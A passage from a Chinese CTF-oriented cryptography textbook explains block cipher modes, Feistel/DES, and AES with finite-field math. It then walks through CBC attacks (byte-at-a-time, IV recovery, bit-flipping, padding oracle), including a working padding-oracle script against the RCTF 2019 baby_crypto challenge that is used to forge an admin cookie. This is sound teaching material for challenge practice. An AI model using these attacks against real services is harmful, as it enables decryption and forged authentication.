在 CBC（密码块链接）模式中，每个明文块在与前一个密码块进行异或（XOR）操作后被加密（图 7.13）。在这种模式下，每个密文块都依赖于它之前的所有明文块；此外，第一个块需要使用一个初始化向量。

![](img/506531_1_En_7_Fig13_HTML.png)

图 7.13 CBC

假设第一个块的索引为 1，那么 CBC 的加密和解密可以表示如下：

$$ {\displaystyle \begin{array}{c}{C}_0=\mathrm{IV}\cdots {C}_i=E\left({P}_i\oplus {C}_{i-1}\right)\\ {}{C}_0=\mathrm{IV}\cdots {P}_i=D\left({C}_i\right)\oplus {C}_{i-1}\end{array}} $$

#### 7.3.1.3 OFB



OFB（输出反馈）模式将分组密码转换为同步流密码，它使用密钥再次加密前一次加密的输出（首次加密初始化向量 IV），加密结果作为密钥流，然后与明文块进行异或运算以获得密文。由于异或运算的对称性，加密和解密操作是相同的，如图 7.14 所示。OFB 模式可以用以下公式表示：
![$$ {\displaystyle \begin{array}{c}{O}_0=\mathrm{IV}\\ {}{O}_i=E\left({O}_{i-1}\right)\\ {}{C}_i={P}_i\oplus {O}_i\\ {}{P}_i={C}_i\oplus {O}_i\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equf.png)
![](img/506531_1_En_7_Fig14_HTML.png)

图 7.14

OFB

#### 7.3.1.4 CFB

CFB（密码反馈）与 OFB 类似，不同之处在于它使用前一个块的密文作为当前块的输入，而 OFB 使用前一个分组密码的输出而不是最终密文（图 7.15）。
![](img/506531_1_En_7_Fig15_HTML.png)

图 7.15

CFB

CFB 的加密和解密可以表示为：
![$$ {\displaystyle \begin{array}{c}{C}_0=\mathrm{IV}\\ {}{C}_i={P}_i\oplus E\left({C}_{i-1}\right)\\ {}{P}_i={C}_i\oplus E\left({C}_{i-1}\right)\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equg.png)

#### 7.3.1.5 CTR

CTR 模式（计数器模式，CM）也称为 ICM 模式（整数计数器模式）和 SIC 模式（分段整数计数器）。与 OFB 类似，CTR 通过加密计数器的连续值来产生密钥流，从而将分组密码转换为流密码。实际上，计数器可以是任何保证在长时间内不会产生重复输出的函数，但使用计数器是最简单和最常见的做法。CTR 模式具有与 OFB 类似的特性，但也允许在解密过程中进行随机访问，这意味着解密过程可以从密文中的任何块开始，而不是从第一个块开始。

图 7.16 中的“Nonce”与其他图中的 IV（初始化向量）相同。IV 和计数器应该连接起来，以便相同的明文产生不同的密文。
![](img/506531_1_En_7_Fig16_HTML.png)

图 7.16

CTR

### 7.3.2 Feistel 密码与 DES

#### 7.3.2.1 Feistel 密码

在密码学中，Feistel 密码用于构建分组密码的对称结构，以德国物理学家和密码学家 Horst Feistel 的名字命名，通常称为 Feistel 网络。他是在美国 IBM 工作时进行这项开创性研究的。多种著名的分组密码使用这种方案，包括 DES、Twofish、XTEA、Blowfish 等。Feistel 密码的优点是加密和解密操作非常相似，在某些情况下甚至完全相同，只需要反转密钥排列。图 7.17 展示了 Feistel 密码的加密和解密结构。
![](img/506531_1_En_7_Fig17_HTML.png)

图 7.17

Feistel 密码

每个明文块被分成两部分，`L[0]`和`R[0]`，其中`R[0]`和密钥被传入轮函数`F`，`F`函数的结果与明文的另一部分`L[0]`进行异或运算，形成`R[1]`，而`L[1]`被赋值为`R[0]`，即每一轮都有
![$$ {\displaystyle \begin{array}{l}{L}_{i+1}={R}_i\\ {}{R}_{i+1}={L}_i\oplus F\left({R}_i,{K}_i\right)\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equh.png)
经过`n`轮操作后，你可以得到密文（`R[n + 1]`，`L[n + 1]`）。解密实际上是按相反顺序执行整个加密操作。
![$$ {\displaystyle \begin{array}{l}{R}_i={L}_{i+1}\\ {}{L}_i={R}_{i+1}\oplus F\left({L}_{i+1},{K}_i\right)\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equi.png)
经过`n`轮操作后，你可以得到明文（`L[0]`，`R[0]`）。

请注意，Feistel 密码在每轮加密中只加密一半的字节，并且轮函数`F`不需要是可逆的。本质上，轮函数`F`可以被视为一个随机生成器，如果无法预测每一轮生成的数据，那么攻击者就无法以此为突破口攻击密码系统。

#### 7.3.2.2 DES

DES（数据加密标准）是一种基于 Feistel 结构的典型密码算法，于 1976 年被美国国家标准局确立为联邦信息处理标准（FIPS），此后在国际上得到广泛应用。DES 是一种使用 56 位密钥的对称密钥算法，由于密钥相对较短，并且被怀疑包含美国国家安全局（NSA）的后门，DES 算法在首次推出时就存在争议，受到了严格审查，并推动了现代分组密码及其密码分析的发展。

1.  初始置换

首先，DES 将以一种称为初始置换的方式处理用户输入，其中用户输入将按照表 7.1 所示的顺序进行替换。

表 7.1

IP

| 58 | 50 | 42 | 34 | 26 | 18 | 10 | 2 |
| 60 | 52 | 44 | 36 | 28 | 20 | 12 | 4 |
| 62 | 54 | 46 | 38 | 30 | 22 | 14 | 6 |
| 64 | 56 | 48 | 40 | 32 | 24 | 16 | 8 |
| 57 | 49 | 41 | 33 | 25 | 17 | 9 | 1 |
| 59 | 51 | 43 | 35 | 27 | 19 | 11 | 3 |
| 61 | 53 | 45 | 37 | 29 | 21 | 13 | 5 |
| 63 | 55 | 47 | 39 | 31 | 23 | 15 | 7 |

根据该表，用户输入`M`的第 58 位成为结果`IP`的第一位，`M`的第 50 位成为`IP`的第二位，依此类推。以下是特定输入`M`经过`IP`后的结果。
```
M = 0000 0001 0010 0011 0100 0101 0110 0111 1000 1001 1010 1011 1100 1101 1110 1111
IP = 1100 1100 0000 0000 1100 1100 1111 1111 1111 0000 1010 1010 1111 0000 1010 1010
```
将`IP`分成长度相等的左右两部分，得到初始的`L`和`R`值。
```
L0 = 1100 1100 0000 0000 1100 1100 1111 1111
R0 = 1111 0000 1010 1010 1111 0000 1010 1010
```

2.  子密钥的生成

首先，传入的原始密钥根据表 7.2 进行替换，生成一个 64 位密钥。表中的第一个数字是 57，这意味着原始密钥的第 57 位成为置换密钥`key+`的第一位；同样，原始密钥的第 49 位成为置换密钥的第二位。请注意，此处的操作仅从原始密钥中取 56 位；原始密钥每个字节的最高有效位未被使用。

表 7.2

PC-1

| 57 | 49 | 41 | 33 | 25 | 17 | 9 |
| 1 | 58 | 50 | 42 | 34 | 26 | 18 |
| 10 | 2 | 59 | 51 | 43 | 35 | 27 |
| 19 | 11 | 3 | 60 | 52 | 44 | 36 |
| 63 | 55 | 47 | 39 | 31 | 23 | 15 |
| 7 | 62 | 54 | 46 | 38 | 30 | 22 |
| 14 | 6 | 61 | 53 | 45 | 37 | 29 |
| 21 | 13 | 5 | 28 | 20 | 12 | 4 |



以下是输入密钥转换为置换密钥的示例。
`key = 00010011 00110100 01010111 01111001 10011011 10111100 11011111 11110001`
`key+ = 1111000 0110011 0010101 0101111 0101010 1011001 1001111 0001111`

获得置换密钥后，将其分为两部分，`C0` 和 `D0`。
`C0 = 1111000 0110011 0010101 0101111`
`D0 = 0101010 1011001 1001111 0001111`

获得 `C0` 和 `D0` 后，可以通过对 `C0` 和 `D0` 进行循环左移来获得 `C1`-`C16` 和 `D1`-`D16` 的值，每次循环左移的位数如下。
`1 1 2 2 2 2 2 2 1 2 2 2 2 2 2 1`

例如，对于前面的 `C0` 和 `D0`，在第一轮中将它们左移一位得到 `C1` 和 `D1`，而进一步左移一位则得到 `C2` 和 `D2`。
`C1 = 1110000110011001010101011111`
`D1 = 1010101011001100111100011110`
`C2 = 1100001100110010101010111111`
`D2 = 0101010110011001111000111101`

接下来，通过组合每组 `Cn` 和 `Dn`，我们得到 16 个数据块，每个块有 56 位。最后，通过应用表 7.3 中的另一次置换，我们得到 `K1` 到 `K16`。

**表 7.3 PC-2**

| 14 | 17 | 11 | 24 | 1 | 5 |
| 3 | 28 | 15 | 6 | 21 | 10 |
| 23 | 19 | 12 | 4 | 26 | 8 |
| 16 | 7 | 27 | 20 | 13 | 2 |
| 41 | 52 | 31 | 37 | 47 | 55 |
| 30 | 40 | 51 | 45 | 33 | 48 |
| 44 | 49 | 39 | 56 | 34 | 53 |
| 46 | 42 | 50 | 36 | 29 | 32 |

例如，对于前面提到的 `C1D1`，计算得出对应的 `K1`。
`C1D1 = 1110000 1100110 0101010 1011111 1010101 0110011 0011110 0011110`
`K1 = 000110 110000 001011 101111 111111 000111 000001 110010`

### 7.3.2.3 轮函数

DES 中使用的轮函数 `F` 如图 7.18 所示。

![图 7.18 DES (来自 Wikipedia-DES)](img/506531_1_En_7_Fig18_HTML.png)

每轮输入将进入 `E` 函数并扩展到 48 位。扩展方法类似于之前的置换过程，使用表 7.4。

**表 7.4 E 位选择表**

| 32 | 1 | 2 | 3 | 4 | 5 |
| 4 | 5 | 6 | 7 | 8 | 9 |
| 8 | 9 | 10 | 11 | 12 | 13 |
| 12 | 13 | 14 | 15 | 16 | 17 |
| 16 | 17 | 18 | 19 | 20 | 21 |
| 20 | 21 | 22 | 23 | 24 | 25 |
| 24 | 25 | 26 | 27 | 28 | 29 |
| 28 | 29 | 30 | 31 | 32 | 1 |

以下是输入经 `E` 函数扩展的示例。
`R0 = 1111 0000 1010 1010 1111 0000 1010 1010`
`E(R0) = 011110 100001 010101 010101 011110 100001 010101 010101`

扩展完成后，此输入与相应的子密钥进行异或，产生 48 位数据。这 48 位被分为八组六位数据，用于索引 `S1` 到 `S8` 表中的相应元素。`S1` 到 `S8` 中元素的索引范围是 0 到 15，即 4 位。最后，这八个 4 位数字将再次组合在一起，作为 32 位数据，然后经过另一次置换操作以获得 `F` 函数的输出。置换操作与之前的没有区别，但表已更改。

#### 7.3.2.3 示例

**示例 7.1**

2018 N1CTF N1ES，该挑战给出了加密密钥和相应的加密算法，要求参与者逆向工程解密算法。加密算法的核心代码片段如下。

```python
def round_add(a, b):
    f = lambda x, y: x + y - 2 * (x & y)
    res = ''
    for i in range(len(a)):
        res += chr(f(ord(a[i]), ord(b[i])))
    return res

def generate(o):
    k = permutate(s_box, o)
    b = []
    for i in range(0, len(k), 7):
        b.append(k[i:i+7] + [1])
    c = []
    for i in range(32):
        pos = 0
        x = 0
        for j in b[i]:
            x += (j<<pos)
            pos += 1
        c.append((0x10001**x) % (0x7f))
    return c

class N1ES:
    def gen_subkey(self):
        o = string_to_bits(self.key)
        k = []
        for i in range(8):
            o = generate(o)
            k.extend(o)
            o = string_to_bits([chr(c) for c in o[0:24]])
        self.Kn = []
        for i in range(32):
            self.Kn.append(map(chr, k[i * 8: i * 8 + 8]))
        return

    def encrypt(self, plaintext):
        for i in range(len(plaintext) / 16):
            block = plaintext[i * 16:(i + 1) * 16]
            L = block[:8]
            R = block[8:]
            for round_cnt in range(32):
                L, R = R, (round_add(L, self.Kn[round_cnt]))
            L, R = R, L
            res += L + R
        return res
```

该算法显然是一个 Feistel 结构，其中 `F` 函数是 `round_add`，但没有异或操作，`F` 函数的输出直接用作每轮加密的结果。

编写解密代码相对容易。基本上，你可以重用加密函数的代码，然后翻转子密钥以对应每轮使用的子密钥。

```python
def decrypt(self,ciphertext):
    res = ''
    for i in range(len(ciphertext) / 16):
        block = ciphertext[i * 16:(i + 1) * 16]
        L = block[:8]
        R = block[8:]
        for round_cnt in range(32):
            L, R =R, (round_add(L, self.Kn[31-round_cnt]))
        L, R = R, L
        res += L + R
    return res
```

### 7.3.3 AES

AES（高级加密标准），也称为 Rijndael 加密，是一种被美国政府采用作为 DES 替代品的加密标准，已被多方分析并在全球范围内使用。与 DES 不同，AES 不使用 Feistel 结构，它在每轮中加密所有 128 位，并且 AES 加密过程在 4×4 字节矩阵上进行，也称为“状态”，其初始值是一个明文块（明文块中的一个元素是 1 字节）。

AES 加密的每一轮（最后一轮除外）包括四个步骤：

1.  **轮密钥加**：矩阵中的每个字节与轮密钥进行异或操作，每个子密钥由密钥生成方案生成。
2.  **字节替换**：通过一个非线性替换函数，每个字节被查找表中的相应字节替换。
3.  **行移位**：循环移位矩阵的每一行。
4.  **列混合**：使用线性操作混合每列的 4 个字节。此步骤在最后一个加密循环中省略，并由轮密钥加替代。

由于 AES 的部分操作在特定的有限域中进行，我们需要了解有限域。

#### 7.3.3.1 有限域

有限域是包含有限数量元素的域，可以简单理解为一个有限元素集合，其中可以对包含的元素执行加法、减法、乘法和除法等操作。

在密码学中，有限域 `GF(p)` 是一个重要的域，其中 `p` 是一个质数。简单来说，`GF(p) = mod p`，因为一个数模 `p` 的结果必然在 [0, p−1] 区间内。对于域中的元素 `a` 和 `b`，`(a+b) mod p` 和 `(a*b) mod p` 的结果都是域中的元素。`GF(p)` 中的加法和乘法与普通加法和乘法相同，只是是在模 p 下进行，但减法和除法利用其负元素进行运算。任何元素 `a ∈ GF(q)` 都有一个乘法逆元 `a^(–1)` 和一个加法负元 `-a`，使得 `a * (a^(–1)) = 1` 且 `a+(-a)=0`。

计算乘法逆元需要扩展欧几里得算法（`egcd`）。假设 `a*x + b*y = 1`，同时对两边取模 `b`，则 `a*x + b*y ≡ 1 (mod b)`，即 `a*x ≡ 1 (mod b)`。`x` 是 `a (mod b)` 的乘法逆元，类似地，`y` 是 `b (mod a)` 的逆元。



通过收集扩展欧几里得算法产生的方程的逆序，可以得到整个方程的整数解。例如，`3x` + `11y` = 1。首先，使用扩展欧几里得算法，得到以下方程。

$$ {\displaystyle \begin{array}{c}11=3\times 3+2\\ {}3=2\times 1+1\end{array}} $$

然后改写为余数形式。

$$ 1=2\times \left(-1\right)+3\times 1 $$

(7.1)

$$ 2=3\times \left(-3\right)+11\times 1 $$

(7.2)

接着，

$$ 1=\left[3\times \left(-3\right)+11\times 1\right]\times \left(-1\right)+3\times 1 $$

化简后，可以得到

$$ 3\times 4+11\times \left(-1\right)=1 $$

此时，我们得到了一个解 `x`=4，它是 3 模 11 的逆元。

当然，没有必要手动实现有限域的各种运算，因为有许多工具包含有限域运算，可以直接使用。

##### 示例 7.2

SUCTF 2018 Magic，此挑战的核心代码如下。

```python
def getMagic():
    magic = []
    with open("magic.txt") as f:
        while True:
            line = f.readline()
            if (line):
                line = int(line, 16)
                magic.append(line)
            else:
                break
    return magic

def playMagic(magic, key):
    cipher = 0
    for i in range(len(magic)):
        cipher = cipher << 1
        t = magic[i] & key
        c = 0
        while t:
            c = (t & 1) ^ c
            t = t >> 1
        cipher = cipher ^ c
    return cipher

def main():
    key = flag[5:-1]
    assert len(key) == 32
    key = key.encode("hex")
    key = int(key, 16)
    magic = getMagic()
    cipher = playMagic(magic, key)
    cipher = hex(cipher)[2:-1]
    with open("cipher.txt", "w") as f:
        f.write(cipher + "\n")
```

`magic`文件存储了 256 个十六进制数，整个代码的加密逻辑是每轮对数字和明文进行按位与运算，然后进行异或运算，最后输出结果。异或和按位与运算是否等同于某些 GF(2)运算？异或算法如下。

$$ {\displaystyle \begin{array}{l}0\oplus 1=1\\ {}0\oplus 0=0\\ {}1\oplus 1=0\end{array}}\kern2em {\displaystyle \begin{array}{l}0+1\left(\operatorname{mod}2\right)=1\\ {}0+0\left(\operatorname{mod}2\right)=0\\ {}1+1\left(\operatorname{mod}2\right)=0\end{array}} $$

异或运算实际上等同于在 GF(2)上的加法。同样，按位与运算等同于 GF(2)上的乘法。通过这种转换，整个脚本本质上是一个 GF(2)上的 256 元线性方程组，而求解线性方程组的最佳方法是求解系数矩阵的逆。

我们可以使用 sage 来计算有限域上矩阵的逆，如下所示。

```
sage: a = matrix(GF(2), [[1,1], [1,0]])
sage: a ^ (-1)
[0 1]
[1 1]
```

计算出系数矩阵的逆后，通过将其与密文相乘即可得到明文。

### 7.3.3.2 Rijndael 密钥调度

AES 中使用的算法称为 Rijndael 密钥调度，它根据主密钥生成一系列子密钥。在每一轮中，数据需要与 128 位的子密钥进行异或。

假设主密钥是以下矩阵。

$$ \left|\begin{array}{cccc}5\mathrm{a}&amp; 55&amp; 57&amp; 20\\ {}05&amp; 3\mathrm{b}&amp; 56&amp; 32\\ {}\mathrm{f}6&amp; 5\mathrm{e}&amp; 7\mathrm{d}&amp; 5\mathrm{a}\\ {}17&amp; \mathrm{e}2&amp; \mathrm{b}8&amp; 70\end{array}\right| $$

首先，取出最后一行`|17 e2 b8 70|`，左移变为`|e2 b8 70 17|`；然后通过查找 SBOX 中的值转换为`|cd 36 ee 77|`。接着，第一个元素与`Rcon`数组的第一个元素进行异或，`Rcon`是一个预定义数组，其中第*i*项是 GF(2⁸)下 2 的 i-1 次幂。

GF(2⁸)下的运算类似于 GF(2)，其中数字被视为该域中的七次多项式。以下是一个简单的例子。

$$ \mathrm{多项式}:{x}⁶+{x}⁴+x+1\kern1em \mathrm{二进制}:\left\{01010011\right\}\kern1em \mathrm{十进制}:\left\{53\right\} $$

如你所见，多项式中的每个系数对应于二进制形式中的一个位，因此你可以将 GF(2⁸)下的运算直接转换为多项式之间的运算。然而，运算结果可能超过 255，因此需要转换超出范围的数字。在 GF(2)中，结果直接模 2，但在 GF(2⁸)域中，指定了一个多项式，两个多项式相乘的结果然后对该多项式取模。AES 中使用以下多项式。

$$ p(x)={x}⁸+{x}⁴+{x}³+x+1 $$

例如，`Rcon`中的第 9 项可以如下计算。

$$ {x}⁸=p(x)+{x}⁴+{x}³+x+1\to {x}⁸\equiv \left({x}⁴+{x}³+x+1\right)\operatorname{mod}p(x) $$

因此，第 9 个多项式是`x`⁴ + `x`³ + `x` + 1，其对应的十进制值是 27。

这样就得到了`Rcon`数组。对于之前获得的数据`|cd 36 ee 77|`，将其第一个字节与`Rcon[1]`进行异或运算，得到`|cc 36 ee 77|`，然后将此行与主密钥的第一行`|5a 55 57 20|`进行异或，得到第二子密钥的第一行`|96 63 b9 57|`。

然后，第二子密钥的后续行等于其在第二子密钥中的前一行与第一子密钥中对应行进行异或（图 7.19）。

![](img/506531_1_En_7_Fig19_HTML.png)

图 7.19 Rijndael 密钥调度

最后，经过 10 轮操作后，得到 AES 每一轮使用的子密钥。

### 7.3.3.3 AES 流程

1.  **轮密钥加**：在输入和子密钥之间执行异或运算。

2.  **字节替换**：状态数组中的字节被替换为它们在`sbox`中对应的元素。替换的代码如下。

    ```python
    row = (data & 0xf0) >> 4;
    col = data & 0x0f;
    data = sbox[16*row + col];
    ```

    此步骤的逆操作也相对简单：在`sbox`中查找数据的索引。为了更容易查找`sbox`，我们可以准备一个逆`sbox`，它对应于数据在`sbox`中的索引。

3.  **行移位**：根据以下规则转置矩阵。

    $$ \left|\begin{array}{cccc}{a}_1&amp; {a}_2&amp; {a}_3&amp; {a}_4\\ {}{a}_5&amp; {a}_6&amp; {a}_7&amp; {a}_8\\ {}{a}_9&amp; {a}_{10}&amp; {a}_{11}&amp; {a}_{12}\\ {}{a}_{13}&amp; {a}_{14}&amp; {a}_{15}&amp; {a}_{16}\end{array}\right|\kern1em {\displaystyle \begin{array}{c}\kern1em \\ {}\mathrm{Shift}\ 1\\ {}\mathrm{Shift}\ 2\\ {}\mathrm{Shift}\ 3\end{array}}\kern1em \left|\begin{array}{cccc}{a}_1&amp; {a}_2&amp; {a}_3&amp; {a}_4\\ {}{a}_6&amp; {a}_7&amp; {a}_8&amp; {a}_5\\ {}{a}_{11}&amp; {a}_{12}&amp; {a}_9&amp; {a}_{10}\\ {}{a}_{16}&amp; {a}_{13}&amp; {a}_{14}&amp; {a}_{15}\end{array}\right| $$

    此步骤的逆操作不同之处在于它将左移操作替换为右移操作。

4.  **列混合**：将每个输入列视为一个向量，并将其与 GF(2⁸)扩展域上的一个固定矩阵相乘，该矩阵实际上是由向量`|2 1 1 3|`逐位变换得到的。



矩阵乘法的逆运算通过乘以该矩阵的逆矩阵来完成。对应的逆矩阵也可以使用`sage`获得：
```
sage: k.<a> = GF(2)[]
sage: l.<x> = GF(2⁸, modulus = a⁸ + a⁴ + a³ + a + 1)
sage: res = []
sage: for i in xrange(4):
....:     res2 = []
....:     t = [2, 1, 1, 3]
....:     for j in xrange(4):
....:         res2.append(l.fetch_int(t[(j+i)%4]))
....:     res.append(res2)
sage: res = Matrix(res)
sage: res
[    x     1     1 x + 1]
[    1     1 x + 1     x]
[    1 x + 1     x     1]
[x + 1     x     1     1]
sage: res.inverse()
[x³ + x² + x x³ + x + 1 x³ + x² + 1     x³ + 1]
[ x³ + x + 1 x³ + x² + 1     x³ + 1 x³ + x² + x]
[x³ + x² + 1     x³ + 1 x³ + x² + x x³ + x + 1]
[     x³ + 1 x³ + x² + x x³ + x + 1 x³ + x² + 1]
```

尽管专门考察这一步骤的密码学挑战相对较少，但在逆向挑战中并不罕见，类似的挑战可以在这里找到：[`github.com/veritas501/attachment_in_blog/tree/master/Gadgetzan`](https://github.com/veritas501/attachment_in_blog/tree/master/Gadgetzan)。

#### 7.3.3.4 常见攻击

1.  **逐字节攻击**

    例如，对于`pwnable.kr`的`crypto1`，核心代码如下。
    ```
    BLOCK_SIZE = 16
    PADDING = '\x00'
    pad = lambda s: s + (BLOCK_SIZE - len(s) % BLOCK_SIZE) * PADDING
    EncodeAES = lambda c, s: c.encrypt(pad(s)).encode('hex')
    DecodeAES = lambda c, e: c.decrypt(e.decode('hex'))
    key = 'erased. but there is something on the real source code'
    iv = 'erased. but there is something on the real source code'
    cookie = 'erased. but there is something on the real source code'
    def AES128_CBC(msg):
        cipher = AES.new(key, AES.MODE_CBC, iv)
        return DecodeAES(cipher, msg).rstrip(PADDING)
    def authenticate(e_packet):
        packet = AES128_CBC(e_packet)
        id = packet.split('-')[0]
        pw = packet.split('-')[1]
        if packet.split('-')[2] != cookie:
            return 0 # request is not originated from expected server
        if hashlib.sha256(id+cookie).hexdigest() == pw and id == 'guest':
            return 1
        if hashlib.sha256(id+cookie).hexdigest() == pw and id == 'admin':
            return 2
        return 0
    def request_auth(id, pw):
        packet = '{0}-{1}-{2}'.format(id, pw, cookie)
        e_packet = AES128_CBC(packet)
        print 'sending encrypted data ({0})'.format(e_packet)
        return authenticate(e_packet)
    ```

    这个挑战需要成功认证，让服务器认为我们是管理员用户以获取 flag。`request_auth`函数打印加密的数据包，我们可以控制这个数据包中的`id`和`pw`。

    在`AES_CBC`模式下加密的第一个数据块是明文与`IV`异或后的结果，而`IV`是固定的，因此加密相同数据的结果必然相同。你可以利用这一特性构造数据，使得“id-pw-”的长度为 15，最后一个字节将是`cookie`的第一个字节（图 7.20）。此时，我们可以获得整个块加密后的结果。然后，我们可以用一个猜测的字节填充最后一个字节，构造另一个数据（图 7.21）。
    ![](img/506531_1_En_7_Fig20_HTML.png)
    *图 7.20 逐字节攻击*

    ![](img/506531_1_En_7_Fig21_HTML.png)
    *图 7.21 逐字节攻击*

    如果我们构造的数据的加密结果恰好等于之前的加密结果，则证明用于加密该数据的数据与之前的数据相同，我们就成功猜出了`cookie`的第一个字节。

    这种攻击方法不仅可用于`CBC`模式，也可用于`ECB`模式的加密。

2.  **CBC-IV-检测**

    此攻击可用于获取`CBC`模式中未知的`IV`值。首先，在`CBC`模式下解密。
    ![$$ {\displaystyle \begin{array}{l}{P}_1=D\left({C}_1\right)\oplus \mathrm{IV}\\ {}{P}_2=D\left({C}_2\right)\oplus {C}_1\\ {}{P}_3=D\left({C}_3\right)\oplus {C}_2\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equs.png)
    假设此时`C[1]`和`C[3]`相等，且`C[2]`是一个全零块。
    ![$$ {\displaystyle \begin{array}{l}{P}_1=D\left({C}_1\right)\oplus \mathrm{IV}\\ {}{P}_2=D\left({}^{\hbox{'}}\backslash \mathrm{x}{00^{\hbox{'}}}^{\ast}\mathrm{BLOCK}\_\mathrm{LEN}\right)\oplus {C}_1\\ {}{P}_3=D\left({C}_1\right)\oplus \left({}^{\hbox{'}}\backslash \mathrm{x}{00^{\hbox{'}}}^{\ast}\mathrm{BLOCK}\_\mathrm{LEN}\right)=D\left({C}_1\right)\end{array}} $$](img/506531_1_En_7_Chapter_TeX_Equt.png)
    因此`D(C[1])`的值已知，通过将`D(C[1])`与`P[1]`异或即可得到`IV`的值。

3.  **CBC-比特翻转**

    这种攻击在 Web 挑战中很常见，其中密文可以被任意控制，通过改变前一个块的密文来影响后续块解密后的明文，如图 7.22 所示。
    ![](img/506531_1_En_7_Fig22_HTML.png)
    *图 7.22 CBC 比特翻转*

    在解密函数之后，数据将与前一个块的密文进行异或，从而控制解密后的明文。当然，由于第一个块的密文被改变，解密函数后第一个块的明文无法被控制，但如果可以控制`IV`，也可以控制第一组数据的解密结果。
    ```
    enc1 = aes_enc(key,iv,'a' * 32)
    enc2 = chr(ord(enc1[0]) ^ 3) + enc1[1:]
    aes_dec(key, iv, enc2)
    "\xf1\x8eLP\xfb\x80'%\xce\xa2}qSN;\xe5baaaaaaaaaaaaaaa"
    ```
    如上代码所示，加密数据的第一个字节被异或了 3（将‘a’变为‘b’），然后执行解密操作，你可以看到第二个块明文中的第一个字节字符‘a’已经变成了‘b’。

4.  **CBC-填充预言机**

    假设我们能够与服务器交互，并从服务器得知填充是否正常，那么就有可能利用此类攻击。服务器提供的信息在密码学中被称为预言机，因此这里的预言机是一个`CBC-填充预言机`。当使用分组密码算法时，数据被逐块加密，不足的部分通常使用图 7.23 所示的填充方法（`PKCS#7`填充算法）进行加密。
    ![](img/506531_1_En_7_Fig23_HTML.png)
    *图 7.23 填充*

    如果填充不正确，服务器在解密时会抛出异常。如果你能获得密文`Y`，那么构造消息`C = F + Y`。你可以使用类似于`CBC-比特翻转`的技术，通过修改`F`的最后一个字节来改变明文的最后一个字节。

    通常，`F`被设置为随机值，因此当`Y`的最后一个字节为‘\x01’时，填充错误不会发生的概率很高。如果倒数第二个字节的解密结果是‘\x02’，且`Y`的最后一个字节的解密结果是‘\x02’，则不会报错，因此你可以生成一个新的`Y`或改变检测策略。

    当检测到`F(n - 1)`的无错误值时，可以使用以下公式计算`Y`最后一个字节对应的明文。

    获得最后一个字节的值后，你可以用同样的方式探测其他字节的值。这样，就可以获得秘密`F`的解密函数结果。此外，如果你能控制用于加密的`IV`，可以使用类似于`比特翻转`的技术修改`IV`，从而控制解密后的明文。请注意，CTF 中遇到的挑战通常不是标准的`填充预言机攻击`，需要根据不同的情况灵活调整。



以下是使用 Padding-Oracle 攻击 RCTF 2019 年`baby_crypto`题目的一个示例。程序的主要逻辑如下。

```python
key = os.urandom(16)
iv = os.urandom(16)
salt = key…
##### 获取用户的用户名和密码
cookie = b"admin:0;username:%s;password:%s" %(username.encode(), password.encode())
hv = sha1(salt +cookie)
print("Your cookie:")
… # 输出 cookie, iv, hv
while True:
    try:
        print("Input your cookie:")
        iv, cookie_padded_encrypted, hv # 从输入读取
        cookie_padded # 使用用户输入解密 cookie
        try:
            okie = unpad(cookie_padded)
        except Exception as e:
            print("Invalid padding")
            continue
        if not is_valid_hash(cookie, hv):
            print("Invalid hash")
            continue
        … # 检查 cookie 是否匹配 hv
        …… # 如果 cookie 中 admin=1，则输出 flag
```

设置管理员标志位的代码如下。

```python
for part in cookie.split(b";"):
    k, v = part.split(b":")
    info[k] = v
```

程序没有验证重复的键，因此你可以通过在之前的加密后直接添加一个`admin:1`字符串来将管理员标志设置为 1。如果没有哈希验证，你可以直接修改`iv`的值，从而在解密第一个密文块的结果中将管理员标志改为 1。

为了使解密后的明文最后一块包含`admin:1`，假设输入的用户名和密码都是 5 个 a，你可以构造这样的输入（图 7.24）来将明文的最后一块从

(S1) `"aaaaa\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b"`

改为

(S2) `"aaaaa;admin:1\x03\x03\x03"`

![](img/506531_1_En_7_Fig24_HTML.png)

图 7.24

输入

该字符串需要使前一个块的密文等于`S[1] ⊕ S`。

然而，我们不希望第二个块的值被改变，因此我们需要继续修改第一个块的值。如果我们知道第二个块的解密明文（`S[1] ⊕ S[2]`），我们就可以用同样的方式修改第一个块的密文，从而控制第二个块的明文。这正是 Padding-Oracle 攻击发挥作用的地方。以下是一个获取`last_chunk2`变量解密值的脚本。

```python
def set_str(s, i, d):
    if i >= 0:
        return s[:i] + chr(d) + s[i+1:]
    else:
        i = len(s) + i
        return s[:i] + chr(d) + s[i+1:]

last_chunk2 = xor_str(S1,S2) # 用于获取解密结果的数据
res = ''
random_f = os.urandom(16) # 随机生成的 F
random_f_r = random_f[0:16]
for i in xrange(0, 16):
    for j in xrange(0, 0x100):
        guess = iv + set_str(random_f, 15-i, j) + last_chunk2
        p.sendline(guess.encode('hex') + hv_hex)
        rr = p.recvuntil('Input your cookie:\n')
        if 'Invalid padding' not in rr:
            t = (i+1) ^ ord(random_f[15-i]) ^ j
            res = res + chr(t)
            for k in xrange(0, len(res)):
                random_f=set_str(random_f,-(k+1), (i+2)^ord(res[k])^ord(random_f_r[15-k]))
            break
res = xor_str(res[::-1], random_f_r)
print(res.encode('hex'))
```

当然，我们还需要新创建的 cookie 的哈希值来通过程序的验证，后续章节将介绍哈希长度扩展攻击的基础知识。请注意，Padding-Oracle 攻击在 CTF 中出现的频率可能远高于其他分组密码攻击，因此你可能需要准备好相应的解题脚本模板。

## 7.4 流密码

流密码是一种对称密钥密码，其基本特征是加密和解密双方使用与明文等长的密钥流，与明文流结合进行加密和解密。密钥流通常是由某种确定性状态的伪随机数生成器生成的比特流，双方使用伪随机数生成器的种子作为密钥，而组合函数通常是按位异或操作。流密码的基本结构如图 7.25 所示。

![](img/506531_1_En_7_Fig25_HTML.png)

图 7.25

流密码

由于伪随机数生成器的初始化是一次性过程，密钥流的生成开销很小，因此流密码在处理较长明文时具有速度优势。相应地，流密码的安全性几乎完全取决于伪随机数生成器生成数据的随机性。

对于一个安全的生成器，通常需要满足以下特性。

*   生成的随机密钥流的周期足够大。
*   种子足够长以抵抗暴力攻击。
*   种子中 1 个位置的变化会导致序列的剧烈变化（雪崩效应）。
*   生成的密钥流能够抵抗统计分析，例如频率分析。
*   当获得少量密钥流时，无法恢复整个生成器的状态。

